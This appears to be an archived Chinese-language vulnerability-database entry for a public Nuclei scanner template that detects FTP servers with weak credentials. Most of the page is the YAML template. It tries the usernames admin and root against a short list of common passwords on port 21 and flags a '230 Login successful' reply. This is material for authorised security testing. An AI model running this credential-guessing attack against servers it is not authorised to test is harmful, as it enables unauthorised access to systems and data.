---
title: 'ftp-weak-credentials: FTP Service - Credential Weakness'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ftp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/network/default-login/ftp-weak-credentials.yaml
biupoc_url: https://poc.biu.life/ti/XWrg0n6NMKFYWZUJ0Kv7PbRVz5tOF8e6fqdttxqyB5Mpc2QrJHUVgZSF3N3iuM_STdpSTWF5mgjhvuBIwKd6xSooHj0Kyi4
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/12010
- https://github.com/projectdiscovery/nuclei-templates/issues/15681
- https://securityscorecard.com/blog/ftp-security-risks/
- https://specopssoft.com/blog/tcp-port-21-ftp-vulnerabilities/
- https://www.fortra.com/resources/vulnerabilities/ftp-clear-text-authentication
- https://dohost.us/index.php/2025/08/04/the-major-security-flaw-of-ftp-plaintext-credentials-and-data/
- https://www.gitguardian.com/remediation/ftp-credential
- https://securitybrief.co.uk/story/hackers-target-ftp-servers-with-weak-passwords-study-finds
- https://www.coursehero.com/tutors-problems/Computer-Science/57377805-8-Exploit-weak-credentials-used-for-FTP-service-on-a-Windows/
- https://medium.com/@josegpach/exploiting-ftp-vulnerabilities-on-metasploitable-2-bbd935d42e23
---

# ftp-weak-credentials: FTP Service - Credential Weakness

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XWrg0n6NMKFYWZUJ0Kv7PbRVz5tOF8e6fqdttxqyB5Mpc2QrJHUVgZSF3N3iuM_STdpSTWF5mgjhvuBIwKd6xSooHj0Kyi4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ftp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An FTP service was accessed with easily guessed credentials.

## PoC

```yaml
id: ftp-weak-credentials

info:
  name: FTP Service - Credential Weakness
  author: pussycat0x,h3h3qaq
  severity: high
  description: An FTP service was accessed with easily guessed credentials.
  reference:
    - https://docs.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/sitedefaults/ftpserver/security/authentication/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 8.5
  metadata:
    max-request: 1
  tags: network,ftp,default-login,service,tcp,vuln

tcp:

  - inputs:
      - data: "USER {{username}}\r\n"
        read: 8
      - data: "PASS {{password}}\r\n"
        read: 8

    host:
      - "{{Hostname}}"
    port: 21

    attack: clusterbomb
    payloads:
      username:
        - admin
        - root
      password:
        - password
        - toor
        - nas
        - guest
        - default
        - pass1
        - stingray

    matchers:
      - type: word
        words:
          - "230 Login successful"
# digest: 490a0046304402206ab021691dc0adc92f107b5890983306c086c7e9d815c691edd02dbd7b0166e7022014c61fcd139c62a17157ea63f4c68047ab52783f78d7fc668ddd71cf8771097f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ftp-weak-credentials-ftp-service-credential-weakness.yaml`](../../pocs/2025/2025_ftp-weak-credentials-ftp-service-credential-weakness.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/network/default-login/ftp-weak-credentials.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12010
- https://github.com/projectdiscovery/nuclei-templates/issues/15681
- https://securityscorecard.com/blog/ftp-security-risks/
- https://specopssoft.com/blog/tcp-port-21-ftp-vulnerabilities/
- https://www.fortra.com/resources/vulnerabilities/ftp-clear-text-authentication
- https://dohost.us/index.php/2025/08/04/the-major-security-flaw-of-ftp-plaintext-credentials-and-data/
- https://www.gitguardian.com/remediation/ftp-credential
- https://securitybrief.co.uk/story/hackers-target-ftp-servers-with-weak-passwords-study-finds
- https://www.coursehero.com/tutors-problems/Computer-Science/57377805-8-Exploit-weak-credentials-used-for-FTP-service-on-a-Windows/
- https://medium.com/@josegpach/exploiting-ftp-vulnerabilities-on-metasploitable-2-bbd935d42e23
